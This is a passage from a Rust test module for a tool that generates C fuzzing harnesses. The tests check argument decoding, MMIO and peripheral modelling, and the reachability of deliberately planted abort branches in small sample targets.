            handle_param_type: "widget_t *".to_owned(),
            init_returns_handle: false,
            init_out_handle_argument: None,
            init_success_nonzero: false,
            handle_field_initializers: Vec::new(),
            output_drain_protocol: None,
            init_step: Some(step("widget_open", Vec::new())),
            op_steps,
            protocol_steps: Vec::new(),
            protocol_objects: Vec::new(),
            receiver_configuration_names: Vec::new(),
            callback_action: None,
            end_step: Some(step("widget_close", Vec::new())),
            target_includes: vec!["widget.h".to_owned()],
            target_includes_dirs: vec![out.clone()],
            target_sources: vec![out.join("widget.c")],
            compile_flags: Vec::new(),
            target_declared_in_header: true,
            c_runtime_include: PathBuf::from(env!("CARGO_MANIFEST_DIR"))
                .join("../../c_runtime")
                .canonicalize()
                .expect("c_runtime dir"),
            type_defs: vec![c_parser::parse_c_type_defs(header).unwrap()],
        };
        generate_c_sequence_harness(args).unwrap();
        let build = Command::new("make")
            .arg("main")
            .current_dir(&out)
            .output()
            .expect("run make");
        assert!(
            build.status.success(),
            "make main failed:\n{}\n{}\n{}",
            String::from_utf8_lossy(&build.stdout),
            String::from_utf8_lossy(&build.stderr),
            fs::read_to_string(out.join("main.c")).unwrap_or_default()
        );
        let layout: serde_json::Value =
            serde_json::from_str(&fs::read_to_string(out.join(SEQUENCE_LAYOUT_FILE)).unwrap())
                .unwrap();
        let control_len = layout["control_len"].as_u64().unwrap() as usize;
        Some((_out_guard, out, control_len))
    }

    /// In a sequence harness, an operation whose parameters all use the input
    /// takes the argument bytes the earlier operations left, never the
    /// control tail, and an operation with a `(length pointer, output
    /// buffer)` pair after a scalar builds.
    #[test]
    fn built_sequence_harness_gives_whole_input_operations_the_argument_bytes_left() {
        let header = "#include <stddef.h>\n\
                      typedef struct widget_t { int total; } widget_t;\n\
                      int widget_open(widget_t *w);\n\
                      int widget_push(widget_t *w, int value);\n\
                      int widget_feed(widget_t *w, const unsigned char *buf, size_t len);\n\
                      int widget_decode(widget_t *w, int level, size_t *out_len, unsigned char *out);\n\
                      int widget_close(widget_t *w);\n";
        let source = "#include \"widget.h\"\n\
                      int widget_open(widget_t *w) { w->total = 0; return 0; }\n\
                      int widget_push(widget_t *w, int value) { w->total += value; return 0; }\n\
                      int widget_feed(widget_t *w, const unsigned char *buf, size_t len) {\n\
                      \x20   if (len) w->total += buf[0];\n\
                      \x20   return 0;\n\
                      }\n\
                      int widget_decode(widget_t *w, int level, size_t *out_len, unsigned char *out) {\n\
                      \x20   if (*out_len) out[0] = (unsigned char)(w->total + level);\n\
                      \x20   return 0;\n\
                      }\n\
                      int widget_close(widget_t *w) { w->total = 0; return 0; }\n";
        let Some((_out_guard, out, control_len)) = build_widget_sequence_harness(
            "seq-layout",
            header,
            source,
            &[
                ("widget_push", &[("value", "int")]),
                (
                    "widget_feed",
                    &[("buf", "const unsigned char *"), ("len", "size_t")],
                ),
                (
                    "widget_decode",
                    &[
                        ("level", "int"),
                        ("out_len", "size_t *"),
                        ("out", "unsigned char *"),
                    ],
                ),
            ],
        ) else {
            return;
        };
        // Argument bytes (push's value and its slot-use byte, then feed's
        // bytes), then the program: push (op 0), then feed (op 1).
        let mut input = vec![7, 0, 0, 0, 0, 0xaa, 0xbb];
        let mut control = vec![0u8; control_len];
        control[0] = 2;
        control[1] = 1;
        control[6] = 1;
        control[7] = 1;
        input.extend_from_slice(&control);
        let args = traced_args(&out, &input, Some("1"));
        let value = traced(&args, "value", None);
        assert_eq!(value["value"], "7");
        assert_eq!(value["span"], serde_json::json!([0, 5]));
        let buf = traced(&args, "buf", None);
        assert_eq!(buf["call"], "widget_feed");
        assert_eq!(buf["span"], serde_json::json!([5, 7]));
        assert_eq!(buf["preview_hex"], "aabb");
        assert_eq!(traced(&args, "len", None)["value"], "2");
        fs::remove_dir_all(&out).ok();
    }

    /// A built harness must be able to hand an unsigned parameter a value with
    /// the top bit set: `0xffffffff` (all input bytes 0xff) used to decode to
    /// `0x7fffffff`, so the planted check below was unreachable from any input.
    #[test]
    fn built_harness_reaches_unsigned_values_with_the_top_bit_set() {
        let make_ok = Command::new("make")
            .arg("--version")
            .output()
            .is_ok_and(|o| o.status.success());
        let clang_ok = Command::new("clang")
            .arg("--version")
            .output()
            .is_ok_and(|o| o.status.success());
        if !make_ok || !clang_ok {
            eprintln!("skipping unsigned range e2e: clang/make unavailable");
            return;
        }
        let (_out_guard, out) = temp_dir("unsigned_range_e2e");
        let c_runtime = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("../../c_runtime")
            .canonicalize()
            .expect("c_runtime dir");
        let target_c = out.join("target.c");
        fs::write(
            &target_c,
            "#include <stdlib.h>\n\
             int select_bit(unsigned int bit_index) {\n\
             \x20   if (bit_index == 0xffffffffu) abort();\n\
             \x20   return (int)(bit_index & 1u);\n\
             }\n",
        )
        .unwrap();
        let mut args = direct_args("select_bit", out.clone());
        args.params = vec![CParameter {
            name: "bit_index".to_owned(),
            c_type: "unsigned int".to_owned(),
        }];
        args.target_sources = vec![target_c];
        args.c_runtime_include = c_runtime;
        generate_c_direct_harness(args).unwrap();
        let build = Command::new("make")
            .arg("main")
            .current_dir(&out)
            .output()
            .expect("run make");
        assert!(
            build.status.success(),
            "make main failed:\n{}\n{}",
            String::from_utf8_lossy(&build.stdout),
            String::from_utf8_lossy(&build.stderr)
        );
        let low = out.join("low.bin");
        fs::write(&low, [0x01, 0x00, 0x00, 0x00]).unwrap();
        let run = crate::harness_command(out.join("main"))
            .arg(&low)
            .output()
            .unwrap();
        assert!(
            run.status.success(),
            "a small value must not reach the planted check: {}",
            String::from_utf8_lossy(&run.stderr)
        );
        let high = out.join("high.bin");
        fs::write(&high, [0xff, 0xff, 0xff, 0xff]).unwrap();
        let run = crate::harness_command(out.join("main"))
            .arg(&high)
            .output()
            .unwrap();
        assert!(
            !run.status.success(),
            "0xffffffff must be reachable from the input bytes: {}",
            String::from_utf8_lossy(&run.stderr)
        );
        fs::remove_dir_all(&out).ok();
    }

    /// HDF-5 deliverable 2: a polled-register reader harness must fabricate the
    /// peripheral read accessor(s) and drive a fuzz-controlled SEQUENCE of reads —
    /// each call draws the NEXT value from the fuzz input — so a value-gated branch
    /// on the Nth read is reachable. The emitted source must carry the sequence
    /// drive (an advancing fuzz cursor feeding the accessor), not a constant.
    #[test]
    fn peripheral_reader_harness_drives_a_fuzz_controlled_read_sequence() {
        let (_out_guard, out) = temp_dir("periph_seq");
        let mut args = direct_args("radar_status_poll", out.clone());
        args.return_type = "int".to_owned();
        args.environment = Some(CEnvironmentModel {
            peripheral_readers: vec![CPeripheralReader {
                return_type: "uint32_t".to_owned(),
                name: "mmio_read32".to_owned(),
                params: vec![CPeripheralParam {
                    c_type: "volatile uint32_t *".to_owned(),
                    name: "reg".to_owned(),
                }],
            }],
            fuzz_driven_callbacks: false,
            mmio_windows: Vec::new(),
        });
        let result = generate_c_direct_harness(args).unwrap();
        let main = fs::read_to_string(&result.main_c).unwrap();

        // The accessor is synthesized with the exact BSP signature and EXTERNAL
        // linkage (the target that calls it is often a separate TU).
        assert!(
            main.contains("\nuint32_t mmio_read32(volatile uint32_t * reg)"),
            "must synthesize the peripheral read accessor with external linkage: {main}"
        );
        // Its unused argument is void-cast (survives -Wunused-parameter -Werror).
        assert!(
            main.contains("(void)reg;"),
            "accessor must void its arg: {main}"
        );
        // Each read draws the NEXT fuzz value (a SEQUENCE, not a constant).
        assert!(
            main.contains("return (uint32_t)_bhf_env_next_u32();"),
            "each read must draw the next fuzz value: {main}"
        );
        // The fuzz-fed source advances an index across successive reads.
        assert!(
            main.contains("_bhf_env_data[_bhf_env_index++]"),
            "the source must advance across successive reads: {main}"
        );
        // And it is armed from THIS iteration's input.
        assert!(
            main.contains("_bhf_env_data = Data;") && main.contains("_bhf_env_index = 0;"),
            "the source must be armed from the current fuzz input: {main}"
        );
    }

    /// HDF-6 D4: with `fuzz_driven_callbacks` set on the environment model, a
    /// synthesized callback trampoline draws its return (the parse/dispatch decision
    /// the caller loops on) from the fuzz-fed source instead of a no-op `return 0;`.
    /// Without the flag the same target emits the constant trampoline.
    #[test]
    fn environment_model_fuzz_drives_the_callback_trampoline() {
        let cb_target = |fuzz_driven_callbacks: bool, tag: &str| -> String {
            let (_out_guard, out) = temp_dir(tag);
            let mut args = direct_args("dispatch_with_cb", out);
            args.params = vec![CParameter {
                name: "cb".to_owned(),
                c_type: "int (*)(void *)".to_owned(),
            }];
            args.environment = Some(CEnvironmentModel {
                // A peripheral reader keeps `_bhf_env_next_u32` referenced regardless
                // of the callback wiring under test.
                peripheral_readers: vec![CPeripheralReader {
                    return_type: "uint32_t".to_owned(),
                    name: "poll_reg".to_owned(),
                    params: Vec::new(),
                }],
                fuzz_driven_callbacks,
                mmio_windows: Vec::new(),
            });
            let result = generate_c_direct_harness(args).unwrap();
            fs::read_to_string(&result.main_c).unwrap()
        };

        let driven = cb_target(true, "cb_driven");
        assert!(
            driven.contains("return (int)_bhf_env_next_u32();"),
            "fuzz-driven callback trampoline must draw its return from the fuzz source: {driven}"
        );

        let constant = cb_target(false, "cb_const");
        assert!(
            constant.contains("return 0;"),
            "without the flag the trampoline keeps its constant return: {constant}"
        );
        assert!(
            !constant.contains("return (int)_bhf_env_next_u32();"),
            "the flag is off by default: {constant}"
        );
    }

    /// #341: a target that reads a device register at a fixed address gets
    /// that page mapped by the harness and refilled from each input, so a
    /// branch gated on the register's value is reachable: the planted abort
    /// behind `STATUS == 0xA5` fires for an input that starts with 0xA5 and
    /// not for one that does not. Without the window the read would SEGV.
    #[test]
    fn a_mapped_mmio_window_makes_a_register_gated_branch_reachable() {
        let tools_ok = ["make", "clang"].iter().all(|tool| {
            Command::new(tool)
                .arg("--version")
                .output()
                .is_ok_and(|o| o.status.success())
        });
        if !tools_ok || !cfg!(target_os = "linux") {
            eprintln!("skipping mmio window e2e: needs Linux, clang and make");
            return;
        }
        let (_out_guard, out) = temp_dir("mmio_window_e2e");
        let c_runtime = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("../../c_runtime")
            .canonicalize()
            .expect("c_runtime dir");
        let target_c = out.join("target.c");
        fs::write(
            &target_c,
            "#include <stdint.h>\n#include <stdlib.h>\n\
             #define STATUS (*(volatile uint32_t *)0x40011000u)\n\
             int read_status(int unused) {\n\
             \x20   (void)unused;\n\
             \x20   if ((STATUS & 0xffu) == 0xa5u) abort();\n\
             \x20   return 0;\n\
             }\n",
        )
        .unwrap();
        let mut args = direct_args("read_status", out.clone());
        args.params = vec![CParameter {
            name: "unused".to_owned(),
            c_type: "int".to_owned(),
        }];
        args.target_sources = vec![target_c];
        args.c_runtime_include = c_runtime;
        // The second window lies in ASan's shadow gap on x86-64 (the
        // Cortex-M system control space): this ASan build cannot map it.
        args.environment = Some(CEnvironmentModel {
            mmio_windows: vec![
                CMmioWindow::new(0x4001_1000, 0x1000, Some("STATUS")),
                CMmioWindow::new(0xe000_e000, 0x1000, Some("SCB_CPUID")),
            ],
            ..CEnvironmentModel::default()
        });
        let result = generate_c_direct_harness(args).unwrap();
        let main = fs::read_to_string(&result.main_c).unwrap();
        assert!(
            main.contains("{ (uintptr_t)0x40011000u, 0x1000u, \"STATUS\" }"),
            "the window table names the device page: {main}"
        );
        let build = Command::new("make")
            .arg("main")
            .current_dir(&out)
            .output()
            .expect("run make");
        assert!(
            build.status.success(),
            "make main failed:\n{}\n{}",
            String::from_utf8_lossy(&build.stdout),
            String::from_utf8_lossy(&build.stderr)
        );
        let run = |name: &str, bytes: &[u8]| {
            let input = out.join(name);
            fs::write(&input, bytes).unwrap();
            crate::harness_command(out.join("main"))
                .arg(&input)
                .output()
                .unwrap()
        };
        let quiet = run("quiet.bin", &[0x11, 0, 0, 0]);
        assert!(
            quiet.status.success(),
            "a status other than 0xA5 runs clean: {}",
            String::from_utf8_lossy(&quiet.stderr)
        );
        let gated = run("gated.bin", &[0xa5, 0, 0, 0]);
        assert!(
            !gated.status.success(),
            "the register-gated abort is reachable from the input"
        );
        assert!(
            !String::from_utf8_lossy(&gated.stderr).contains("SEGV"),
            "the register read itself does not fault: {}",
            String::from_utf8_lossy(&gated.stderr)
        );
        // Asked, the harness names the windows it could map and runs no
        // target: the shadow-gap window is not among them.
        let probe = crate::harness_command(out.join("main"))
            .env("BHF_MMIO_PROBE", "1")
            .arg(out.join("gated.bin"))
            .output()
            .unwrap();
        assert!(probe.status.success(), "{probe:?}");
        let mapped = String::from_utf8_lossy(&probe.stdout);
        assert!(
            mapped.starts_with("0x40011000 0x1000 STATUS\n"),
            "{mapped}{}",
            String::from_utf8_lossy(&probe.stderr)
        );
        if cfg!(target_arch = "x86_64") {
            assert_eq!(mapped, "0x40011000 0x1000 STATUS\n");
        }
        fs::remove_dir_all(&out).ok();
    }

    /// The environment model is strictly opt-in: with `environment: None` the
    /// harness carries none of the fuzz-fed-source machinery (byte-for-byte
    /// unchanged from before HDF-5).
    #[test]
    fn no_environment_model_emits_no_peripheral_machinery() {
        let (_out_guard, out) = temp_dir("periph_none");
        let mut args = direct_args("plain_target", out);
        args.params = vec![CParameter {
            name: "data".to_owned(),
            c_type: "const char *".to_owned(),
        }];
        let result = generate_c_direct_harness(args).unwrap();
        let main = fs::read_to_string(&result.main_c).unwrap();
        assert!(
            !main.contains("_bhf_env_next_u32"),
            "no env source when opt-out"
        );
        assert!(
            !main.contains("_bhf_env_data = Data;"),
            "no env arming when opt-out"
        );
    }

    /// Generation writes arg-layout.json: every parameter in decode order
    /// with its input source, decoder, width, endianness, bounds and pairing,
    /// and where the call's whole-input parameters take the remaining bytes.
    #[test]
    fn direct_harness_writes_its_argument_layout() {
        use crate::arg_layout::{ArgLayout, LayoutStep};
        let (_out_guard, out) = temp_dir("arg_layout_c");
        let defs = c_parser::parse_c_type_defs(
            "typedef unsigned char u8_t;\ntypedef unsigned int u32_t;\n",
        )
        .unwrap();
        let mut args = direct_args("read_bits", out.clone());
        args.params = vec![
            CParameter {
                name: "data".to_owned(),
                c_type: "const u8_t *".to_owned(),
            },
            CParameter {
                name: "bit_index".to_owned(),
                c_type: "u32_t".to_owned(),
            },
            CParameter {
                name: "name".to_owned(),
                c_type: "const char *".to_owned(),
            },
        ];
        args.type_defs = vec![defs];
        generate_c_direct_harness(args).unwrap();
        let layout = ArgLayout::read(&out).expect("arg-layout.json").unwrap();
        assert_eq!(layout.language, "c");
        assert_eq!(layout.harness, "direct");
        assert_eq!(layout.harness_format_version, crate::HARNESS_FORMAT_VERSION);
        assert!(layout.static_decode);
        let kinds: Vec<String> = layout
            .steps
            .iter()
            .map(|step| match step {
                LayoutStep::Param(p) => format!("{}:{}:{}", p.name, p.input, p.decoder),
                LayoutStep::Remainder { call, sized } => format!("remainder:{call}:{sized}"),
                LayoutStep::Opaque { what } => format!("opaque:{what}"),
            })
            .collect();
        assert_eq!(
            kinds,
            [
                "bit_index:cursor:scalar",
                "name:cursor:length_prefixed_string",
                "remainder:target:false",
                "data:remainder:input_buffer",
            ]
        );
        let params: Vec<_> = layout.params().collect();
        assert_eq!(params[0].index, 1);
        assert_eq!(params[0].width, Some(4));
        assert_eq!(params[0].endianness.as_deref(), Some("little"));
        assert_eq!(params[0].value_kind.as_deref(), Some("u32"));
        assert_eq!(params[1].max_len, Some(4096));
        assert_eq!(params[2].copied, Some(true));
        // The layout decodes a testcase the way the harness does.
        let decoded = layout.decode(b"\x2a\x00\x00\x00\x02\x00hiTAIL");
        let value = |name: &str| decoded.iter().find(|a| a.name == name).unwrap();
        assert_eq!(value("bit_index").value.as_deref(), Some("42"));
        assert_eq!(value("name").preview_hex.as_deref(), Some("6869"));
        assert_eq!(value("data").span, Some([8, 12]));
    }

    #[test]
    fn a_buffer_length_pair_is_recorded_as_paired_in_the_layout() {
        let (_out_guard, out) = temp_dir("arg_layout_pair");
        let mut args = direct_args("parse_record", out.clone());
        args.params = vec![
            CParameter {
                name: "buf".to_owned(),
                c_type: "const unsigned char *".to_owned(),
            },
            CParameter {
                name: "buflen".to_owned(),
                c_type: "size_t".to_owned(),
            },
            CParameter {
                name: "tag".to_owned(),
                c_type: "int".to_owned(),
            },
        ];
        generate_c_direct_harness(args).unwrap();
        let layout = crate::arg_layout::ArgLayout::read(&out).unwrap().unwrap();
        let by = |name: &str| layout.params().find(|p| p.name == name).unwrap().clone();
        assert_eq!(by("buf").paired_with.as_deref(), Some("buflen"));
        assert_eq!(by("buflen").paired_with.as_deref(), Some("buf"));
        assert_eq!(by("buflen").decoder, "input_length");
        assert_eq!(by("buf").copied, Some(false), "the pair views the input");
        assert_eq!(by("tag").order, 0, "the scalar is decoded first");
        let decoded = layout.decode(b"\x07\x00\x00\x00ABC");
        let value = |name: &str| decoded.iter().find(|a| a.name == name).unwrap().clone();
        assert_eq!(value("tag").value.as_deref(), Some("7"));
        assert_eq!(value("buflen").value.as_deref(), Some("3"));
        assert_eq!(value("buf").preview_hex.as_deref(), Some("414243"));
    }

    #[test]
    fn variadic_format_param_uses_neutralised_decoder() {
        // A custom variadic logger whose format param is NOT named fmt/format
        // (`void my_log(int level, const char *message, ...)`). The last fixed
        // `char *` before the `...` is the printf format; it must be decoded with
        // bhf_c_format_string (which strips `%`), NOT bhf_c_string — the harness
        // passes no matching varargs, so a fuzzed `%s` would crash vfprintf (a
        // harness format/argument mismatch FALSE POSITIVE).
        let (_out_guard, out) = temp_dir("vararg_fmt");
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: Vec::new(),
            drive_plan: None,
            harness_id: "H-VARFMT".to_owned(),
            output_dir: out.clone(),
            source_path: PathBuf::from("/tmp/mylog.c"),
            target: CFunction {
                variadic: true,
                ..cfunction("my_log")
            },
            params: vec![
                CParameter {
                    name: "level".to_owned(),
                    c_type: "int".to_owned(),
                },
                CParameter {
                    name: "message".to_owned(),
                    c_type: "const char *".to_owned(),
                },
            ],
            return_type: "void".to_owned(),
            target_includes: vec!["mylog.h".to_owned()],
            target_includes_dirs: vec![PathBuf::from("/tmp")],
            target_sources: vec![PathBuf::from("/tmp/mylog.c")],
            compile_flags: Vec::new(),
            target_declared_in_header: false,
            c_runtime_include: PathBuf::from("/tmp/c_runtime"),
            type_defs: Vec::new(),
            result_cleanup: None,
        };
        let result = generate_c_direct_harness(args).unwrap();
        let main = fs::read_to_string(&result.main_c).unwrap();
        assert!(
            main.contains("char *message = bhf_c_format_string(&Cur, 4096)"),
            "the variadic format param must be %-neutralised: {main}"
        );
        // #416: the declaration keeps the `...`; a variadic definition called
        // through a fixed-arity prototype is undefined behavior, and conflicts
        // with the target's own prototype where the harness sees it.
        assert!(
            main.contains("extern void my_log(int, const char *, ...);"),
            "the forward declaration keeps the ellipsis: {main}"
        );
    }

    #[test]
    fn file_loader_path_param_is_driven_via_tempfile() {
        // Campaign #25: pugixml-style `load_file(const char *path_)` — a bare
        // `path`/`path_` param to a file-LOADER is a filesystem path, not an in-band
        // string. Decoded as a random bhf_c_string it ENOENTs and the parser never
        // runs (hollow false-clean). Route it through the tempfile content decoder so
        // the file's CONTENT is the fuzz input.
        let (_out_guard, out) = temp_dir("loadfile_path");
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: Vec::new(),
            drive_plan: None,
            harness_id: "H-LOADFILE".to_owned(),
            output_dir: out.clone(),
            source_path: PathBuf::from("/tmp/doc.c"),
            target: cfunction("doc_load_file"),
            params: vec![CParameter {
                name: "path_".to_owned(),
                c_type: "const char *".to_owned(),
            }],
            return_type: "int".to_owned(),
            target_includes: vec!["doc.h".to_owned()],
            target_includes_dirs: vec![PathBuf::from("/tmp")],
            target_sources: vec![PathBuf::from("/tmp/doc.c")],
            compile_flags: Vec::new(),
            target_declared_in_header: false,
            c_runtime_include: PathBuf::from("/tmp/c_runtime"),
            type_defs: Vec::new(),
            result_cleanup: None,
        };
        let result = generate_c_direct_harness(args).unwrap();
        let main = fs::read_to_string(&result.main_c).unwrap();
        assert!(
            main.contains("bhf_make_tempfile") || main.contains("_bhf_tmp"),
            "a file-loader path param must be driven via a tempfile, not bhf_c_string: {main}"
        );
        assert!(
            !main.contains("path_ = bhf_c_string"),
            "the path must NOT be a random in-band string: {main}"
        );
        let _ = fs::remove_dir_all(&out);
    }

    #[test]
    fn integer_index_out_pointer_with_byte_buffer_is_pinned_zero() {
        // Campaign #9: qoi_read_32(const unsigned char *bytes, int *p) — `bytes` is a
        // lone byte buffer and `p` is an in/out index the callee walks
        // (`bytes[(*p)++]`). Fuzzing `*p` full-range against the Size-bounded buffer
        // is a guaranteed heap-OOB on short/0-byte input. The index storage must be
        // pinned to 0 (the caller's seed), not a fuzzed value.
        let (_out_guard, out) = temp_dir("idx_ptr");
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: Vec::new(),
            drive_plan: None,
            harness_id: "H-IDX".to_owned(),
            output_dir: out.clone(),
            source_path: PathBuf::from("/tmp/qoi.c"),
            target: cfunction("qoi_read_32"),
            params: vec![
                CParameter {
                    name: "bytes".to_owned(),
                    c_type: "const unsigned char *".to_owned(),
                },
                CParameter {
                    name: "p".to_owned(),
                    c_type: "int *".to_owned(),
                },
            ],
            return_type: "unsigned int".to_owned(),
            target_includes: vec!["qoi.h".to_owned()],
            target_includes_dirs: vec![PathBuf::from("/tmp")],
            target_sources: vec![PathBuf::from("/tmp/qoi.c")],
            compile_flags: Vec::new(),
            target_declared_in_header: false,
            c_runtime_include: PathBuf::from("/tmp/c_runtime"),
            type_defs: Vec::new(),
            result_cleanup: None,
        };
        let result = generate_c_direct_harness(args).unwrap();
        let main = fs::read_to_string(&result.main_c).unwrap();
        assert!(
            main.contains("int _bhf_out_p = (int)0;"),
            "the index out-pointer must be pinned to 0: {main}"
        );
        assert!(
            !main.contains("bhf_i32(&Cur)") || !main.contains("_bhf_out_p = (int)bhf_i32"),
            "the index out-pointer must NOT be fuzzed full-range: {main}"
        );
        let _ = fs::remove_dir_all(&out);
    }

    #[test]
    fn builder_returning_its_handle_frees_return_not_consumed_param() {
        // Campaign #10: a C builder that RETURNS the same handle type it takes (sds
        // `sds sdscatlen(sds s, const void *t, size_t len)` reallocs `s` and returns
        // the NEW live pointer). Freeing the stale `s` param after the realloc is a
        // UAF/double-free. The harness must free the RETURN value via the known
        // destructor and SUPPRESS the consumed param's free.
        let (_out_guard, out) = temp_dir("sds_builder");
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: vec![CHandleLifecycle {
                handle_type: "sds".to_owned(),
                init: Some("sdsempty".to_owned()),
                delete: Some("sdsfree".to_owned()),
                init_returns_handle: true,
                init_args: Vec::new(),
            }],
            drive_plan: None,
            harness_id: "H-SDS".to_owned(),
            output_dir: out.clone(),
            source_path: PathBuf::from("/tmp/sds.c"),
            target: cfunction("sdscatlen"),
            params: vec![
                CParameter {
                    name: "s".to_owned(),
                    c_type: "sds".to_owned(),
                },
                CParameter {
                    name: "t".to_owned(),
                    c_type: "const void *".to_owned(),
                },
                CParameter {
                    name: "len".to_owned(),
                    c_type: "size_t".to_owned(),
                },
            ],
            return_type: "sds".to_owned(),
            target_includes: vec!["sds.h".to_owned()],
            target_includes_dirs: vec![PathBuf::from("/tmp")],
            target_sources: vec![PathBuf::from("/tmp/sds.c")],
            compile_flags: Vec::new(),
            target_declared_in_header: false,
            c_runtime_include: PathBuf::from("/tmp/c_runtime"),
            type_defs: Vec::new(),
            result_cleanup: None,
        };
        let result = generate_c_direct_harness(args).unwrap();
        let main = fs::read_to_string(&result.main_c).unwrap();
        // The handle is constructed via its returning constructor.
        assert!(main.contains("sds s = sdsempty()"), "{main}");
        // The return value is captured and freed via the known destructor.
        assert!(main.contains("sds R = "), "return must be captured: {main}");
        assert!(
            main.contains("if (R) sdsfree(R)"),
            "the live return value must be freed: {main}"
        );
        // The consumed (possibly-realloc'd) param free must be SUPPRESSED.
        assert!(
            !main.contains("sdsfree(s)"),
            "the stale param free must be suppressed (UAF/double-free): {main}"
        );
        let _ = fs::remove_dir_all(&out);
    }

    #[test]
    fn constructor_returning_handle_frees_return_value() {
        // redis `sdsnewlen(const void *, size_t) -> sds` returns a fresh handle
        // with a known lifecycle destructor. Even though it does not consume an
        // existing sds param, dropping R leaks on every successful input.
        let (_out_guard, out) = temp_dir("sds_ctor_return");
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: vec![CHandleLifecycle {
                handle_type: "sds".to_owned(),
                init: Some("sdsempty".to_owned()),
                delete: Some("sdsfree".to_owned()),
                init_returns_handle: true,
                init_args: Vec::new(),
            }],
            drive_plan: None,
            harness_id: "H-SDS-CTOR".to_owned(),
            output_dir: out.clone(),
            source_path: PathBuf::from("/tmp/sds.c"),
            target: cfunction("sdsnewlen"),
            params: vec![
                CParameter {
                    name: "init".to_owned(),
                    c_type: "const void *".to_owned(),
                },
                CParameter {
                    name: "initlen".to_owned(),
                    c_type: "size_t".to_owned(),
                },
            ],
            return_type: "sds".to_owned(),
            target_includes: vec!["sds.h".to_owned()],
            target_includes_dirs: vec![PathBuf::from("/tmp")],
            target_sources: vec![PathBuf::from("/tmp/sds.c")],
            compile_flags: Vec::new(),
            target_declared_in_header: false,
            c_runtime_include: PathBuf::from("/tmp/c_runtime"),
            type_defs: Vec::new(),
            result_cleanup: None,
        };
        let result = generate_c_direct_harness(args).unwrap();
        let main = fs::read_to_string(&result.main_c).unwrap();
        assert!(main.contains("sds R = "), "return must be captured: {main}");
        assert!(
            main.contains("if (R) sdsfree(R)"),
            "constructor return must be released via lifecycle destructor: {main}"
        );
        let _ = fs::remove_dir_all(&out);
    }

    #[test]
    fn incomplete_by_value_result_type_is_skipped_cleanly() {
        // §26.4: a target returning a FORWARD-declared (incomplete) struct BY VALUE
        // (stb `stb_cfg` -> `struct stb_cfg_st`) cannot be harnessed — the result
        // capture `<IncompleteType> R = ...;` is rejected by the compiler. The
        // generator must skip it with a precise UnsupportedParamType reason instead
        // of emitting an uncompilable harness.
        let (_out_guard, out) = temp_dir("incomplete_ret");
        let type_defs = vec![c_parser::CTypeDefs {
            structs: vec![c_parser::CStructDef {
                name: "stb_cfg_st".to_owned(),
                fields: Vec::new(),
                line: 1,
                complete: false,
            }],
            enums: Vec::new(),
            typedefs: vec![c_parser::CTypedefDef {
                name: "stb_cfg".to_owned(),
                line: 2,
                underlying: "struct stb_cfg_st".to_owned(),
            }],
        }];
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: Vec::new(),
            drive_plan: None,
            harness_id: "H-INCRET".to_owned(),
            output_dir: out.clone(),
            source_path: PathBuf::from("/tmp/stb.c"),
            target: CFunction {
                return_type: "stb_cfg".to_owned(),
                ..cfunction("stb_make_cfg")
            },
            params: vec![CParameter {
                name: "data".to_owned(),
                c_type: "const char *".to_owned(),
            }],
            return_type: "stb_cfg".to_owned(),
            target_includes: vec!["stb.h".to_owned()],
            target_includes_dirs: vec![PathBuf::from("/tmp")],
            target_sources: vec![PathBuf::from("/tmp/stb.c")],
            compile_flags: Vec::new(),
            target_declared_in_header: false,
            c_runtime_include: PathBuf::from("/tmp/c_runtime"),
            type_defs,
            result_cleanup: None,
        };
        let err = generate_c_direct_harness(args).expect_err("incomplete result must be skipped");
        let msg = err.to_string();
        assert!(
            msg.contains("incomplete type") && msg.contains("struct stb_cfg_st"),
            "skip reason must name the incomplete result type: {msg}"
        );
    }

    #[test]
    fn pointer_to_incomplete_result_type_still_builds() {
        // The guard must NOT skip a target returning a POINTER to an incomplete
        // type (stb's typical `stb_cfg *stb_new_cfg(...)`) — a pointer to an
        // incomplete type is a legal local declaration.
        let (_out_guard, out) = temp_dir("incomplete_ret_ptr");
        let type_defs = vec![c_parser::CTypeDefs {
            structs: vec![c_parser::CStructDef {
                name: "stb_cfg_st".to_owned(),
                fields: Vec::new(),
                line: 1,
                complete: false,
            }],
            enums: Vec::new(),
            typedefs: vec![c_parser::CTypedefDef {
                name: "stb_cfg".to_owned(),
                line: 2,
                underlying: "struct stb_cfg_st".to_owned(),
            }],
        }];
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: Vec::new(),
            drive_plan: None,
            harness_id: "H-INCRETPTR".to_owned(),
            output_dir: out.clone(),
            source_path: PathBuf::from("/tmp/stb.c"),
            target: CFunction {
                return_type: "stb_cfg *".to_owned(),
                ..cfunction("stb_new_cfg")
            },
            params: vec![CParameter {
                name: "data".to_owned(),
                c_type: "const char *".to_owned(),
            }],
            return_type: "stb_cfg *".to_owned(),
            target_includes: vec!["stb.h".to_owned()],
            target_includes_dirs: vec![PathBuf::from("/tmp")],
            target_sources: vec![PathBuf::from("/tmp/stb.c")],
            compile_flags: Vec::new(),
            target_declared_in_header: false,
            c_runtime_include: PathBuf::from("/tmp/c_runtime"),
            type_defs,
            result_cleanup: None,
        };
        generate_c_direct_harness(args).expect("pointer-to-incomplete result must still harness");
    }

    #[test]
    fn non_variadic_trailing_string_stays_plain() {
        // A fixed-arity function's trailing `const char *name` is an ordinary
        // string and must keep the plain bhf_c_string decoder (no over-trigger of
        // the variadic-format heuristic).
        let (_out_guard, out) = temp_dir("plain_str");
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: Vec::new(),
            drive_plan: None,
            harness_id: "H-PLAIN".to_owned(),
            output_dir: out.clone(),
            source_path: PathBuf::from("/tmp/p.c"),
            target: cfunction("greet"),
            params: vec![CParameter {
                name: "name".to_owned(),
                c_type: "const char *".to_owned(),
            }],
            return_type: "void".to_owned(),
            target_includes: vec!["p.h".to_owned()],
            target_includes_dirs: vec![PathBuf::from("/tmp")],
